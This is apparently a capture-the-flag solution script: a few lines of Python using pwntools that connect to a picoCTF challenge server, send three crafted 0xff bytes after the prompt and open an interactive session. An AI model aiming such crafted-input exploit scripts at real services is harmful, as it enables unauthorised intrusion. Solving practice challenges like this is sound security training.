from pwn import *

io = remote('lonely-island.picoctf.net', 55166)
mess = b'\xff\xff\xff'

io.recvline()
print(io.recvuntil("> ").decode())
io.sendline(mess)
io.interactive()
